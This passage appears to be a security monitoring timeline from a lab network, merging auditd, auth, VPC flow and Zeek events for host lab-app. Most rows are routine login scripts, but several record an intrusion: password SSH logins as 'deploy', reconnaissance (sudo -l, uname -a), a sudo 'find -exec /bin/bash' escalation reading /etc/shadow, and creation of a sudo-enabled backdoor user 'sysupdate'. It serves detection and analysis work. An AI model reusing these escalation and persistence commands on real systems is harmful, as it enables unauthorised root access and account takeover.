| 05:25:58 | lab-app | auditd | lab-app/deploy | exec:cat | cat /var/lib/update-notifier/updates-available | never seen in baseline |
| 05:25:58 | lab-app | auditd | lab-app/deploy | exec:find | find /var/lib/update-notifier/updates-available -newermt | never seen in baseline |
| 05:25:58 | lab-app | auditd | lab-app/deploy | exec:grep | grep -q -m 1 . | never seen in baseline |
| 05:25:58 | lab-app | auditd | lab-app/deploy | exec:dash ×2 | /bin/sh /etc/update-motd.d/91-contract-ua-esm-status | never seen in baseline |
| 05:25:58 | lab-app | auditd | lab-app/deploy | exec:cut | cut -f4 | never seen in baseline |
| 05:25:58 | lab-app | auditd | lab-app/deploy | exec:id | id -u | never seen in baseline |
| 05:25:58 | lab-app | auditd | lab-app/deploy | exec:dash | /bin/sh -e /usr/lib/ubuntu-release-upgrader/release-upgrade-motd | never seen in baseline |
| 05:25:58 | lab-app | auditd | lab-app/deploy | exec:date | date +%s | never seen in baseline |
| 05:25:58 | lab-app | auditd | lab-app/deploy | exec:stat | stat -c %Y /var/lib/ubuntu-release-upgrader/release-upgrade-available | never seen in baseline |
| 05:25:58 | lab-app | auditd | lab-app/deploy | exec:expr | expr 1797477123 + 86400 | never seen in baseline |
| 05:25:58 | lab-app | auditd | lab-app/deploy | exec:cat | cat /var/lib/ubuntu-release-upgrader/release-upgrade-available | never seen in baseline |
| 05:25:58 | lab-app | auditd | lab-app/deploy | exec:dash ×3 | /bin/sh /etc/update-motd.d/92-unattended-upgrades | never seen in baseline |
| 05:25:58 | lab-app | auditd | lab-app/deploy | exec:find | find /var/lib/update-notifier/hwe-eol -newermt | never seen in baseline |
| 05:25:58 | lab-app | auditd | lab-app/deploy | exec:dash ×2 | /bin/sh /etc/update-motd.d/97-overlayroot | never seen in baseline |
| 05:25:58 | lab-app | auditd | lab-app/deploy | exec:sort | sort -r | never seen in baseline |
| 05:25:58 | lab-app | auditd | lab-app/deploy | exec:dash ×3 | egrep | never seen in baseline |
| 05:25:58 | lab-app | auditd | lab-app/deploy | exec:grep | grep -E overlayroot\|/media/root-ro\|/media/root-rw /proc/mounts | never seen in baseline |
| 05:25:58 | lab-app | auditd | lab-app/deploy | exec:dash ×2 | /bin/sh /etc/update-motd.d/98-fsck-at-reboot | never seen in baseline |
| 05:25:58 | lab-app | auditd | lab-app/deploy | exec:id | id -u | never seen in baseline |
| 05:25:58 | lab-app | auditd | lab-app/deploy | exec:stat | stat -c %Y /var/lib/update-notifier/fsck-at-reboot | never seen in baseline |
| 05:25:58 | lab-app | auditd | lab-app/deploy | exec:gawk | awk /proc/uptime | never seen in baseline |
| 05:25:58 | lab-app | auditd | lab-app/deploy | exec:date ×2 | date -d +%s | never seen in baseline |
| 05:25:58 | lab-app | auditd | lab-app/deploy | exec:cat | cat /var/lib/update-notifier/fsck-at-reboot | never seen in baseline |
| 05:25:58 | lab-app | auditd | lab-app/deploy | exec:dash ×2 | /bin/sh /etc/update-motd.d/98-reboot-required | never seen in baseline |
| 05:25:58 | lab-app | auditd | lab-app/deploy | audit_user_start:sshd |  | never seen in baseline |
| 05:25:58 | lab-app | auditd | lab-app/deploy | audit_cred_acq:sshd |  | never seen in baseline |
| 05:25:58 | lab-app | auditd | lab-app/deploy | exec:bash | bash -c | never seen in baseline |
| 05:25:58 | lab-app | auditd | lab-app/deploy | exec:id | id | never seen in baseline |
| 05:25:58 | lab-app | auditd | lab-app/deploy | exec:uname | uname -a | never seen in baseline |
| 05:25:58 | lab-app | auditd | lab-app/deploy | exec:cat | cat /etc/os-release | never seen in baseline |
| 05:25:58 | lab-app | auditd | lab-app/deploy | exec:head | head -2 | never seen in baseline |
| 05:25:58 | lab-app | auditd | lab-app/deploy | exec:sudo | sudo -l | never seen in baseline |
| 05:25:58 | lab-app | auditd | lab-app/deploy | exec:tail | tail -1 | never seen in baseline |
| 05:25:58 | lab-app | auditd | lab-app/deploy | audit_user_acct:sudo |  | never seen in baseline |
| 05:25:58 | lab-app | auditd | lab-app/deploy | exec:ls | ls /home | never seen in baseline |
| 05:25:58 | lab-app | auditd | lab-app/deploy | audit_user_end:sshd" |  | never seen in baseline |
| 05:25:58 | lab-app | auditd | lab-app/deploy | audit_cred_disp:sshd" |  | never seen in baseline |
| 05:26:08 | lab-app | auth | lab-app/deploy | pam:systemd-user:session_closed | Dec 17 05:26:08 ip-10-20-10-16 (sd-pam)[8894]: pam_unix(systemd-user:session): session closed for user deploy | rare alert 5502 level 3 |
| 05:26:08 | lab-app | auditd | lab-app/deploy | exec:systemd-executor | /usr/lib/systemd/systemd-executor --deserialize 10 --log-level info --log-target auto | never seen in baseline |
| 05:26:08 | lab-app | auditd | lab-app/deploy | exec:systemctl | systemctl --user unset-environment SSH_AUTH_SOCK | never seen in baseline |
| 05:26:08 | lab-app | auditd | lab-app/deploy | exec:systemd-executor | /usr/lib/systemd/systemd-executor --deserialize 10 --log-level info --log-target auto | never seen in baseline |
| 05:26:08 | lab-app | auditd | lab-app/deploy | exec:systemctl | systemctl --user unset-environment GSM_SKIP_SSH_AGENT_WORKAROUND | never seen in baseline |
| 05:26:08 | lab-app | auditd | lab-app/root | exec:systemd-user-runtime-dir | /usr/lib/systemd/systemd-user-runtime-dir stop 1001 | never seen in baseline |
| 05:26:11 | lab-data | vpcflow |  | flow:ACCEPT | 10.20.20.138:42620/6 (3087 bytes) | never seen in baseline |
| 05:26:11 | lab-app | vpcflow |  | flow:ACCEPT ×2 | 10.20.10.16:22/6 (2363 bytes) | never seen in baseline |
| 05:26:27 | lab-data | vpcflow |  | flow:ACCEPT | 10.20.20.138:40702/6 (5675 bytes) | never seen in baseline |
| 05:26:28 | lab-app | auth | lab-app/deploy | pam:sshd:session_opened | Dec 17 05:26:28 ip-10-20-10-16 sshd[8968]: pam_unix(sshd:session): session opened for user deploy(uid=1001) by deploy(ui | rare alert 5501 level 3 |
| 05:26:28 | lab-app | auth | lab-app/deploy | pam:systemd-user:session_opened ×2 | Dec 17 05:26:28 ip-10-20-10-16 (systemd)[8972]: pam_unix(systemd-user:session): session opened for user deploy(uid=1001) | rare alert 5501 level 3 |
| 05:26:28 | lab-app | auth | lab-app/deploy | ssh:accepted | Accepted password for deploy from 10.20.20.138 port 39106 ssh2 | alert 40112 level 12 |
| 05:26:28 | lab-app | zeek_conn |  | conn:tcp | 10.20.10.16:22 sent=3559B | never seen in baseline |
| 05:26:28 | lab-app | auditd | lab-app/root | exec:sshd | /usr/sbin/sshd -D -o -o -R | never seen in baseline |
| 05:26:28 | lab-app | auditd |  | audit_user_auth:sshd |  | never seen in baseline |
| 05:26:28 | lab-app | auditd |  | audit_user_acct:sshd |  | never seen in baseline |
| 05:26:28 | lab-app | auditd |  | audit_cred_acq:sshd |  | never seen in baseline |
| 05:26:28 | lab-app | auditd | lab-app/root | exec:systemd-user-runtime-dir | /usr/lib/systemd/systemd-user-runtime-dir start 1001 | never seen in baseline |
| 05:26:28 | lab-app | auditd |  | audit_user_acct:systemd-executor |  | never seen in baseline |
| 05:26:28 | lab-app | auditd |  | audit_cred_acq:systemd-executor |  | never seen in baseline |
| 05:26:28 | lab-app | auditd | lab-app/deploy | audit_user_start:systemd-executor |  | never seen in baseline |
| 05:26:28 | lab-app | auditd | lab-app/deploy | exec:systemd | /usr/lib/systemd/systemd --user | never seen in baseline |
| 05:26:28 | lab-app | auditd | lab-app/deploy | exec:30-systemd-environment-d-generator | /usr/lib/systemd/user-environment-generators/30-systemd-environment-d-generator | never seen in baseline |
| 05:26:28 | lab-app | auditd | lab-app/deploy | exec:systemd-xdg-autostart-generator | /usr/lib/systemd/user-generators/systemd-xdg-autostart-generator /run/user/1001/systemd/generator /run/user/1001/systemd | never seen in baseline |
| 05:26:29 | lab-app | auth | lab-app/deploy | sudo | /usr/bin/find /etc/hostname -exec /bin/bash -c 'id; cat /etc/shadow \| wc -l' ; | rare alert 5402 level 3 |
| 05:26:29 | lab-app | auth | lab-app/root | pam:sudo:session_opened ×2 | Dec 17 05:26:29 ip-10-20-10-16 sudo[9040]: pam_unix(sudo:session): session opened for user root(uid=0) by deploy(uid=100 | rare alert 5501 level 3 |
| 05:26:29 | lab-app | auth | lab-app/root | pam:sudo:session_closed | Dec 17 05:26:29 ip-10-20-10-16 sudo[9040]: pam_unix(sudo:session): session closed for user root | rare alert 5502 level 3 |
| 05:26:29 | lab-app | auth | lab-app/deploy | pam:sshd:session_closed | Dec 17 05:26:29 ip-10-20-10-16 sshd[8968]: pam_unix(sshd:session): session closed for user deploy | rare alert 5502 level 3 |
| 05:26:29 | lab-app | auditd | lab-app/deploy | exec:systemd-executor ×2 | /usr/lib/systemd/systemd-executor --deserialize 12 --log-level info --log-target auto | never seen in baseline |
| 05:26:29 | lab-app | auditd | lab-app/deploy | exec:systemctl ×2 | /bin/systemctl --user set-environment DBUS_SESSION_BUS_ADDRESS=unix:path=/run/user/1001/bus | never seen in baseline |
| 05:26:29 | lab-app | auditd | lab-app/deploy | exec:systemd-executor | /usr/lib/systemd/systemd-executor --deserialize 29 --log-level info --log-target auto | never seen in baseline |
| 05:26:29 | lab-app | auditd | lab-app/deploy | exec:systemctl | systemctl --user set-environment SSH_AUTH_SOCK=/run/user/1001/gnupg/S.gpg-agent.ssh | never seen in baseline |
| 05:26:29 | lab-app | auditd | lab-app/deploy | exec:dash | sh -c -- | never seen in baseline |
| 05:26:29 | lab-app | auditd | lab-app/deploy | exec:env ×4 | /usr/bin/env -i PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin run-parts --lsbsysinit /etc/update-mot | never seen in baseline |
| 05:26:29 | lab-app | auditd | lab-app/deploy | exec:run-parts | run-parts --lsbsysinit /etc/update-motd.d | never seen in baseline |
| 05:26:29 | lab-app | auditd | lab-app/deploy | exec:dash | /bin/sh /etc/update-motd.d/00-header | never seen in baseline |
| 05:26:29 | lab-app | auditd | lab-app/deploy | exec:uname ×3 | uname -o | never seen in baseline |
| 05:26:29 | lab-app | auditd | lab-app/deploy | exec:dash ×2 | /bin/sh /etc/update-motd.d/10-help-text | never seen in baseline |
| 05:26:29 | lab-app | auditd | lab-app/deploy | exec:find | find /var/lib/landscape/landscape-sysinfo.cache -newermt | never seen in baseline |
| 05:26:29 | lab-app | auditd | lab-app/deploy | exec:grep | grep -c ^processor /proc/cpuinfo | never seen in baseline |
| 05:26:29 | lab-app | auditd | lab-app/deploy | exec:bc | bc | never seen in baseline |
| 05:26:29 | lab-app | auditd | lab-app/deploy | exec:cut | cut -f1 -d /proc/loadavg | never seen in baseline |
| 05:26:29 | lab-app | auditd | lab-app/deploy | exec:date | /bin/date | never seen in baseline |
| 05:26:29 | lab-app | auditd | lab-app/deploy | exec:python3.12 ×4 | /usr/bin/python3 /usr/bin/landscape-sysinfo | never seen in baseline |
| 05:26:29 | lab-app | auditd | lab-app/deploy | exec:who | who -q | never seen in baseline |
| 05:26:29 | lab-app | auditd | lab-app/deploy | exec:chmod | chmod 0644 /var/lib/landscape/landscape-sysinfo.cache | never seen in baseline |
| 05:26:29 | lab-app | auditd | lab-app/deploy | exec:dash | /bin/sh /etc/update-motd.d/50-motd-news | never seen in baseline |
| 05:26:29 | lab-app | auditd | lab-app/deploy | exec:cat | cat /var/cache/motd-news | never seen in baseline |
| 05:26:29 | lab-app | auditd | lab-app/deploy | exec:head | head -n 10 | never seen in baseline |
| 05:26:29 | lab-app | auditd | lab-app/deploy | exec:tr | tr -d \000-\011\013\014\016-\037 | never seen in baseline |
| 05:26:29 | lab-app | auditd | lab-app/deploy | exec:cut | cut -c -80 | never seen in baseline |
| 05:26:29 | lab-app | auditd | lab-app/deploy | exec:dash | /bin/sh /etc/update-motd.d/85-fwupd | never seen in baseline |
| 05:26:29 | lab-app | auditd | lab-app/deploy | exec:cat | cat /run/motd.d/85-fwupd | never seen in baseline |
| 05:26:29 | lab-app | auditd | lab-app/deploy | exec:dash | /bin/sh /etc/update-motd.d/90-updates-available | never seen in baseline |
| 05:26:29 | lab-app | auditd | lab-app/deploy | exec:cat | cat /var/lib/update-notifier/updates-available | never seen in baseline |
| 05:26:29 | lab-app | auditd | lab-app/deploy | exec:find | find /var/lib/update-notifier/updates-available -newermt | never seen in baseline |
| 05:26:29 | lab-app | auditd | lab-app/deploy | exec:grep | grep -q -m 1 . | never seen in baseline |
| 05:26:29 | lab-app | auditd | lab-app/deploy | exec:dash ×2 | /bin/sh /etc/update-motd.d/91-contract-ua-esm-status | never seen in baseline |
| 05:26:29 | lab-app | auditd | lab-app/deploy | exec:cut | cut -f4 | never seen in baseline |
| 05:26:29 | lab-app | auditd | lab-app/deploy | exec:id | id -u | never seen in baseline |
| 05:26:29 | lab-app | auditd | lab-app/deploy | exec:dash | /bin/sh -e /usr/lib/ubuntu-release-upgrader/release-upgrade-motd | never seen in baseline |
| 05:26:29 | lab-app | auditd | lab-app/deploy | exec:date | date +%s | never seen in baseline |
| 05:26:29 | lab-app | auditd | lab-app/deploy | exec:stat | stat -c %Y /var/lib/ubuntu-release-upgrader/release-upgrade-available | never seen in baseline |
| 05:26:29 | lab-app | auditd | lab-app/deploy | exec:expr | expr 1797477123 + 86400 | never seen in baseline |
| 05:26:29 | lab-app | auditd | lab-app/deploy | exec:cat | cat /var/lib/ubuntu-release-upgrader/release-upgrade-available | never seen in baseline |
| 05:26:29 | lab-app | auditd | lab-app/deploy | exec:dash ×3 | /bin/sh /etc/update-motd.d/92-unattended-upgrades | never seen in baseline |
| 05:26:29 | lab-app | auditd | lab-app/deploy | exec:find | find /var/lib/update-notifier/hwe-eol -newermt | never seen in baseline |
| 05:26:29 | lab-app | auditd | lab-app/deploy | exec:dash ×2 | /bin/sh /etc/update-motd.d/97-overlayroot | never seen in baseline |
| 05:26:29 | lab-app | auditd | lab-app/deploy | exec:sort | sort -r | never seen in baseline |
| 05:26:29 | lab-app | auditd | lab-app/deploy | exec:dash | egrep | never seen in baseline |
| 05:26:29 | lab-app | auditd | lab-app/deploy | exec:grep | grep -E overlayroot\|/media/root-ro\|/media/root-rw /proc/mounts | never seen in baseline |
| 05:26:29 | lab-app | auditd | lab-app/deploy | exec:dash ×4 | egrep | never seen in baseline |
| 05:26:29 | lab-app | auditd | lab-app/deploy | exec:id | id -u | never seen in baseline |
| 05:26:29 | lab-app | auditd | lab-app/deploy | exec:stat | stat -c %Y /var/lib/update-notifier/fsck-at-reboot | never seen in baseline |
| 05:26:29 | lab-app | auditd | lab-app/deploy | exec:gawk | awk /proc/uptime | never seen in baseline |
| 05:26:29 | lab-app | auditd | lab-app/deploy | exec:date ×2 | date -d +%s | never seen in baseline |
| 05:26:29 | lab-app | auditd | lab-app/deploy | exec:cat | cat /var/lib/update-notifier/fsck-at-reboot | never seen in baseline |
| 05:26:29 | lab-app | auditd | lab-app/deploy | exec:dash ×2 | /bin/sh /etc/update-motd.d/98-reboot-required | never seen in baseline |
| 05:26:29 | lab-app | auditd | lab-app/deploy | audit_user_start:sshd |  | never seen in baseline |
| 05:26:29 | lab-app | auditd | lab-app/deploy | audit_cred_acq:sshd |  | never seen in baseline |
| 05:26:29 | lab-app | auditd | lab-app/deploy | exec:bash | bash -c | never seen in baseline |
| 05:26:29 | lab-app | auditd | lab-app/deploy | exec:sudo | sudo find /etc/hostname -exec /bin/bash -c ; | never seen in baseline |
| 05:26:29 | lab-app | auditd | lab-app/deploy | audit_user_acct:sudo |  | never seen in baseline |
| 05:26:29 | lab-app | auditd | lab-app/deploy | audit_user_cmd:sudo" |  | never seen in baseline |
| 05:26:29 | lab-app | auditd | lab-app/deploy | audit_cred_refr:sudo |  | never seen in baseline |
| 05:26:29 | lab-app | auditd | lab-app/deploy | audit_user_start:sudo |  | never seen in baseline |
| 05:26:29 | lab-app | auditd | lab-app/deploy | exec:find | find /etc/hostname -exec /bin/bash -c ; | alert 100122 level 12; never seen in baseline |
| 05:26:29 | lab-app | auditd | lab-app/deploy | exec:bash | /bin/bash -c | never seen in baseline |
| 05:26:29 | lab-app | auditd | lab-app/deploy | exec:id | id | never seen in baseline |
| 05:26:29 | lab-app | auditd | lab-app/deploy | exec:cat | cat /etc/shadow | never seen in baseline |
| 05:26:29 | lab-app | auditd | lab-app/deploy | exec:wc | wc -l | never seen in baseline |
| 05:26:29 | lab-app | auditd | lab-app/deploy | audit_user_end:sudo" |  | never seen in baseline |
| 05:26:29 | lab-app | auditd | lab-app/deploy | audit_cred_disp:sudo" |  | never seen in baseline |
| 05:26:29 | lab-app | auditd | lab-app/deploy | audit_user_end:sshd" |  | never seen in baseline |
| 05:26:29 | lab-app | auditd | lab-app/deploy | audit_cred_disp:sshd" |  | never seen in baseline |
| 05:26:38 | lab-data | vpcflow |  | flow:ACCEPT | 10.20.20.138:40702/6 (5675 bytes) | never seen in baseline |
| 05:26:38 | lab-app | vpcflow |  | flow:ACCEPT | 10.20.10.16:22/6 (4823 bytes) | never seen in baseline |
| 05:26:39 | lab-app | auth | lab-app/deploy | pam:systemd-user:session_closed | Dec 17 05:26:39 ip-10-20-10-16 (sd-pam)[8973]: pam_unix(systemd-user:session): session closed for user deploy | rare alert 5502 level 3 |
| 05:26:39 | lab-app | auditd | lab-app/deploy | exec:systemd-executor | /usr/lib/systemd/systemd-executor --deserialize 10 --log-level info --log-target auto | never seen in baseline |
| 05:26:39 | lab-app | auditd | lab-app/deploy | exec:systemctl | systemctl --user unset-environment SSH_AUTH_SOCK | never seen in baseline |
| 05:26:39 | lab-app | auditd | lab-app/deploy | exec:systemd-executor | /usr/lib/systemd/systemd-executor --deserialize 10 --log-level info --log-target auto | never seen in baseline |
| 05:26:39 | lab-app | auditd | lab-app/deploy | exec:systemctl | systemctl --user unset-environment GSM_SKIP_SSH_AGENT_WORKAROUND | never seen in baseline |
| 05:26:39 | lab-app | auditd | lab-app/root | exec:systemd-user-runtime-dir | /usr/lib/systemd/systemd-user-runtime-dir stop 1001 | never seen in baseline |
| 05:26:59 | lab-app | auth | lab-app/deploy | ssh:accepted | Accepted password for deploy from 10.20.20.138 port 54912 ssh2 | alert 40112 level 12 |
| 05:26:59 | lab-app | auth | lab-app/deploy | pam:sshd:session_opened ×2 | Dec 17 05:26:59 ip-10-20-10-16 sshd[9053]: pam_unix(sshd:session): session opened for user deploy(uid=1001) by deploy(ui | rare alert 5501 level 3 |
| 05:26:59 | lab-app | auth | lab-app/deploy | pam:systemd-user:session_opened | Dec 17 05:26:59 ip-10-20-10-16 (systemd)[9057]: pam_unix(systemd-user:session): session opened for user deploy(uid=1001) | rare alert 5501 level 3 |
| 05:26:59 | lab-app | zeek_conn |  | conn:tcp | 10.20.10.16:22 sent=3727B | never seen in baseline |
| 05:26:59 | lab-app | auditd | lab-app/root | exec:sshd | /usr/sbin/sshd -D -o -o -R | never seen in baseline |
| 05:26:59 | lab-app | auditd |  | audit_user_auth:sshd |  | never seen in baseline |
| 05:26:59 | lab-app | auditd |  | audit_user_acct:sshd |  | never seen in baseline |
| 05:26:59 | lab-app | auditd |  | audit_cred_acq:sshd |  | never seen in baseline |
| 05:26:59 | lab-app | auditd | lab-app/root | exec:systemd-user-runtime-dir | /usr/lib/systemd/systemd-user-runtime-dir start 1001 | never seen in baseline |
| 05:26:59 | lab-app | auditd |  | audit_user_acct:systemd-executor |  | never seen in baseline |
| 05:26:59 | lab-app | auditd |  | audit_cred_acq:systemd-executor |  | never seen in baseline |
| 05:26:59 | lab-app | auditd | lab-app/deploy | audit_user_start:systemd-executor |  | never seen in baseline |
| 05:26:59 | lab-app | auditd | lab-app/deploy | exec:systemd | /usr/lib/systemd/systemd --user | never seen in baseline |
| 05:26:59 | lab-app | auditd | lab-app/deploy | exec:30-systemd-environment-d-generator | /usr/lib/systemd/user-environment-generators/30-systemd-environment-d-generator | never seen in baseline |
| 05:26:59 | lab-app | auditd | lab-app/deploy | exec:systemd-xdg-autostart-generator | /usr/lib/systemd/user-generators/systemd-xdg-autostart-generator /run/user/1001/systemd/generator /run/user/1001/systemd | never seen in baseline |
| 05:26:59 | lab-app | auditd | lab-app/deploy | exec:systemd-executor ×2 | /usr/lib/systemd/systemd-executor --deserialize 12 --log-level info --log-target auto | never seen in baseline |
| 05:27:00 | lab-app | auth | lab-app/deploy | sudo | /usr/bin/find /etc/hostname -exec /bin/bash -c '#012  useradd -m -s /bin/bash sysupdate && usermod -aG sudo sysupdate#01 | rare alert 5402 level 3 |
| 05:27:00 | lab-app | auth | lab-app/root | pam:sudo:session_opened ×2 | Dec 17 05:27:00 ip-10-20-10-16 sudo[9116]: pam_unix(sudo:session): session opened for user root(uid=0) by deploy(uid=100 | rare alert 5501 level 3 |
| 05:27:00 | lab-app | auth |  | useradd ×2 | Dec 17 05:27:00 ip-10-20-10-16 useradd[9119]: new group: name=sysupdate, GID=1002 | alert 40501 level 15 |
| 05:27:00 | lab-app | auth | lab-app/sysupdate | usermod ×3 | dstuser=sysupdate group=sudo | rare alert 2947 level 5 |
| 05:27:00 | lab-app | auth | lab-app/root | pam:sudo:session_closed | Dec 17 05:27:00 ip-10-20-10-16 sudo[9116]: pam_unix(sudo:session): session closed for user root | rare alert 5502 level 3 |
| 05:27:00 | lab-app | auth | lab-app/deploy | pam:sshd:session_closed | Dec 17 05:27:00 ip-10-20-10-16 sshd[9053]: pam_unix(sshd:session): session closed for user deploy | rare alert 5502 level 3 |
| 05:27:00 | lab-app | vpcflow |  | flow:ACCEPT | 10.20.10.16:22/6 (4711 bytes) | never seen in baseline |
| 05:27:00 | lab-data | vpcflow |  | flow:ACCEPT | 10.20.20.138:39106/6 (5119 bytes) | never seen in baseline |
| 05:27:00 | lab-app | vpcflow |  | flow:ACCEPT | 10.20.10.16:22/6 (4879 bytes) | never seen in baseline |
| 05:27:00 | lab-data | vpcflow |  | flow:ACCEPT | 10.20.20.138:54912/6 (5163 bytes) | never seen in baseline |
| 05:27:00 | lab-app | auditd | lab-app/deploy | exec:systemctl ×2 | /bin/systemctl --user set-environment DBUS_SESSION_BUS_ADDRESS=unix:path=/run/user/1001/bus | never seen in baseline |
| 05:27:00 | lab-app | auditd | lab-app/deploy | exec:systemd-executor | /usr/lib/systemd/systemd-executor --deserialize 29 --log-level info --log-target auto | never seen in baseline |
| 05:27:00 | lab-app | auditd | lab-app/deploy | exec:systemctl | systemctl --user set-environment SSH_AUTH_SOCK=/run/user/1001/gnupg/S.gpg-agent.ssh | never seen in baseline |
| 05:27:00 | lab-app | auditd | lab-app/deploy | exec:dash | sh -c -- | never seen in baseline |
| 05:27:00 | lab-app | auditd | lab-app/deploy | exec:env ×4 | /usr/bin/env -i PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin run-parts --lsbsysinit /etc/update-mot | never seen in baseline |
| 05:27:00 | lab-app | auditd | lab-app/deploy | exec:run-parts | run-parts --lsbsysinit /etc/update-motd.d | never seen in baseline |
| 05:27:00 | lab-app | auditd | lab-app/deploy | exec:dash | /bin/sh /etc/update-motd.d/00-header | never seen in baseline |
| 05:27:00 | lab-app | auditd | lab-app/deploy | exec:uname ×3 | uname -o | never seen in baseline |
| 05:27:00 | lab-app | auditd | lab-app/deploy | exec:dash ×2 | /bin/sh /etc/update-motd.d/10-help-text | never seen in baseline |
| 05:27:00 | lab-app | auditd | lab-app/deploy | exec:find | find /var/lib/landscape/landscape-sysinfo.cache -newermt | never seen in baseline |
| 05:27:00 | lab-app | auditd | lab-app/deploy | exec:cat | cat /var/lib/landscape/landscape-sysinfo.cache | never seen in baseline |
| 05:27:00 | lab-app | auditd | lab-app/deploy | exec:dash | /bin/sh /etc/update-motd.d/50-motd-news | never seen in baseline |
| 05:27:00 | lab-app | auditd | lab-app/deploy | exec:cat | cat /var/cache/motd-news | never seen in baseline |
| 05:27:00 | lab-app | auditd | lab-app/deploy | exec:tr | tr -d \000-\011\013\014\016-\037 | never seen in baseline |
| 05:27:00 | lab-app | auditd | lab-app/deploy | exec:cut ×2 | cut | never seen in baseline |
| 05:27:00 | lab-app | auditd | lab-app/deploy | exec:head | head -n 10 | never seen in baseline |
| 05:27:00 | lab-app | auditd | lab-app/deploy | exec:dash | /bin/sh /etc/update-motd.d/85-fwupd | never seen in baseline |
| 05:27:00 | lab-app | auditd | lab-app/deploy | exec:cat | cat /run/motd.d/85-fwupd | never seen in baseline |
| 05:27:00 | lab-app | auditd | lab-app/deploy | exec:dash | /bin/sh /etc/update-motd.d/90-updates-available | never seen in baseline |
| 05:27:00 | lab-app | auditd | lab-app/deploy | exec:cat | cat /var/lib/update-notifier/updates-available | never seen in baseline |
| 05:27:00 | lab-app | auditd | lab-app/deploy | exec:find | find /var/lib/update-notifier/updates-available -newermt | never seen in baseline |
| 05:27:00 | lab-app | auditd | lab-app/deploy | exec:grep | grep -q -m 1 . | never seen in baseline |
| 05:27:00 | lab-app | auditd | lab-app/deploy | exec:dash ×2 | /bin/sh /etc/update-motd.d/91-contract-ua-esm-status | never seen in baseline |
| 05:27:00 | lab-app | auditd | lab-app/deploy | exec:cut | cut -f4 | never seen in baseline |
| 05:27:00 | lab-app | auditd | lab-app/deploy | exec:id | id -u | never seen in baseline |
| 05:27:00 | lab-app | auditd | lab-app/deploy | exec:dash | /bin/sh -e /usr/lib/ubuntu-release-upgrader/release-upgrade-motd | never seen in baseline |
| 05:27:00 | lab-app | auditd | lab-app/deploy | exec:date | date +%s | never seen in baseline |
| 05:27:00 | lab-app | auditd | lab-app/deploy | exec:stat | stat -c %Y /var/lib/ubuntu-release-upgrader/release-upgrade-available | never seen in baseline |
| 05:27:00 | lab-app | auditd | lab-app/deploy | exec:expr | expr 1797477123 + 86400 | never seen in baseline |
| 05:27:00 | lab-app | auditd | lab-app/deploy | exec:cat | cat /var/lib/ubuntu-release-upgrader/release-upgrade-available | never seen in baseline |
| 05:27:00 | lab-app | auditd | lab-app/deploy | exec:dash ×3 | /bin/sh /etc/update-motd.d/92-unattended-upgrades | never seen in baseline |
| 05:27:00 | lab-app | auditd | lab-app/deploy | exec:find | find /var/lib/update-notifier/hwe-eol -newermt | never seen in baseline |
| 05:27:00 | lab-app | auditd | lab-app/deploy | exec:dash ×2 | /bin/sh /etc/update-motd.d/97-overlayroot | never seen in baseline |
| 05:27:00 | lab-app | auditd | lab-app/deploy | exec:sort | sort -r | never seen in baseline |
| 05:27:00 | lab-app | auditd | lab-app/deploy | exec:dash ×2 | egrep | never seen in baseline |
| 05:27:00 | lab-app | auditd | lab-app/deploy | exec:grep | grep -E overlayroot\|/media/root-ro\|/media/root-rw /proc/mounts | never seen in baseline |
| 05:27:00 | lab-app | auditd | lab-app/deploy | exec:dash ×3 | egrep | never seen in baseline |
| 05:27:00 | lab-app | auditd | lab-app/deploy | exec:id | id -u | never seen in baseline |
| 05:27:00 | lab-app | auditd | lab-app/deploy | exec:stat | stat -c %Y /var/lib/update-notifier/fsck-at-reboot | never seen in baseline |
| 05:27:00 | lab-app | auditd | lab-app/deploy | exec:gawk | awk /proc/uptime | never seen in baseline |
| 05:27:00 | lab-app | auditd | lab-app/deploy | exec:date ×2 | date -d +%s | never seen in baseline |
| 05:27:00 | lab-app | auditd | lab-app/deploy | exec:cat | cat /var/lib/update-notifier/fsck-at-reboot | never seen in baseline |
| 05:27:00 | lab-app | auditd | lab-app/deploy | exec:dash ×2 | /bin/sh /etc/update-motd.d/98-reboot-required | never seen in baseline |
| 05:27:00 | lab-app | auditd | lab-app/deploy | audit_user_start:sshd |  | never seen in baseline |
| 05:27:00 | lab-app | auditd | lab-app/deploy | audit_cred_acq:sshd |  | never seen in baseline |
| 05:27:00 | lab-app | auditd | lab-app/deploy | exec:bash | bash -c | never seen in baseline |
| 05:27:00 | lab-app | auditd | lab-app/deploy | exec:sudo | sudo find /etc/hostname -exec /bin/bash -c ; | never seen in baseline |
| 05:27:00 | lab-app | auditd | lab-app/deploy | audit_user_cmd:sudo" |  | never seen in baseline |
| 05:27:00 | lab-app | auditd | lab-app/deploy | audit_user_acct:sudo |  | never seen in baseline |
| 05:27:00 | lab-app | auditd | lab-app/deploy | audit_cred_refr:sudo |  | never seen in baseline |
| 05:27:00 | lab-app | auditd | lab-app/deploy | audit_user_start:sudo |  | never seen in baseline |
| 05:27:00 | lab-app | auditd | lab-app/deploy | exec:find ×2 | find /etc/hostname -exec /bin/bash -c ; | alert 100122 level 12; never seen in baseline |
| 05:27:00 | lab-app | auditd | lab-app/deploy | exec:bash | /bin/bash -c | never seen in baseline |
| 05:27:00 | lab-app | auditd | lab-app/deploy | exec:useradd | useradd -m -s /bin/bash sysupdate | never seen in baseline |
| 05:27:00 | lab-app | auditd | lab-app/deploy | audit_syscall:useradd ×3 | useradd | never seen in baseline |
| 05:27:00 | lab-app | auditd | lab-app/deploy | audit_add_group:useradd" |  | never seen in baseline |
| 05:27:00 | lab-app | auditd | lab-app/deploy | audit_add_user:useradd" |  | never seen in baseline |
| 05:27:00 | lab-app | auditd | lab-app/deploy | audit_syscall:useradd ×3 | useradd | never seen in baseline |
| 05:27:00 | lab-app | auditd | lab-app/deploy | exec:useradd ×7 | useradd | never seen in baseline |
| 05:27:00 | lab-app | auditd | lab-app/deploy | audit_add_user:useradd" |  | never seen in baseline |
| 05:27:00 | lab-app | auditd | lab-app/deploy | exec:usermod | usermod -aG sudo sysupdate | never seen in baseline |
| 05:27:00 | lab-app | auditd | lab-app/deploy | audit_syscall:usermod ×3 | usermod | never seen in baseline |
| 05:27:00 | lab-app | auditd | lab-app/deploy | audit_user_chauthtok:usermod" ×2 |  | never seen in baseline |
| 05:27:00 | lab-app | auditd | lab-app/deploy | audit_syscall:usermod | usermod | never seen in baseline |
| 05:27:00 | lab-app | auditd | lab-app/deploy | exec:usermod ×6 | usermod | never seen in baseline |
| 05:27:00 | lab-app | auditd | lab-app/deploy | audit_syscall:bash | bash | never seen in baseline |
